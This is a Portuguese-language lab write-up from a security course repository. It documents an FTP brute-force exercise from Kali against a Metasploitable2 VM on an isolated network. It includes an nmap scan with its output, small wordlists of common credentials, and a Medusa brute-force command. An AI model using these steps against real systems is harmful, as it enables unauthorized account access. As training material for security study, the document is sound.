# desafio_dio_cybersec
Força Bruta em FTP — Laboratório com Kali + Metasploitable2

Objetivo

Demonstrar e documentar um ataque de força bruta contra um serviço FTP em um ambiente controlado para fins de aprendizado. O objetivo é entender o processo de reconhecimento, execução e mitigação.

Ambiente

Atacante: Kali Linux — IP: 192.168.56.102

Alvo: Metasploitable2 — serviço FTP — IP: 192.168.56.101 

Rede: VirtualBox — Host-Only / Internal Network 

Ferramentas utilizadas

Nmap — para reconhecimento/identificação de serviços e banners

Medusa — para ataque de força bruta contra FTP

Passos executados

Reconhecimento

nmap -sV -p 21,22,80,445,139 192.168.56.101
.
Identificação das portas abertas .

PORT    STATE SERVICE     VERSION
21/tcp  open  ftp         vsftpd 2.3.4
22/tcp  open  ssh         OpenSSH 4.7p1 Debian 8ubuntu1 (protocol 2.0)
80/tcp  open  http        Apache httpd 2.2.8 ((Ubuntu) DAV/2)
139/tcp open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
445/tcp open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
MAC Address: 08:00:27:EF:73:FF (PCS Systemtechnik/Oracle VirtualBox virtual NIC)
Service Info: OSs: Unix, Linux; CPE: cpe:/o:linux:linux_kernel


![Passo 1](https://github.com/user-attachments/assets/2187767b-50ae-424d-9516-26cdcc0aa342)


Preparação de wordlists

                                                                                                                                                                                 
┌──(alef㉿kali)-[~]
└─$ echo -e "user\nmsfadmin\nadmin\nroot" > users.txt      
                                                                                                                                                                                 
┌──(alef㉿kali)-[~]
└─$ echo -e "123456\npassword\nqwerty\nmsfadmin" > pass.txt


Teste manual

Tentativa manual de login via ftp para confirmar comportamento do servidor.

Execução do brute-force

Comando usado:

medusa -h 192.168.56.101 -U users.txt -P pass.txt -M ftp -t 6



Validação

Login manual com credenciais descobertas e captura de tela / log comprovando acesso ao prompt FTP.

![Passo 2](https://github.com/user-attachments/assets/80c52151-ae41-425c-8830-02c687c5cfb0)

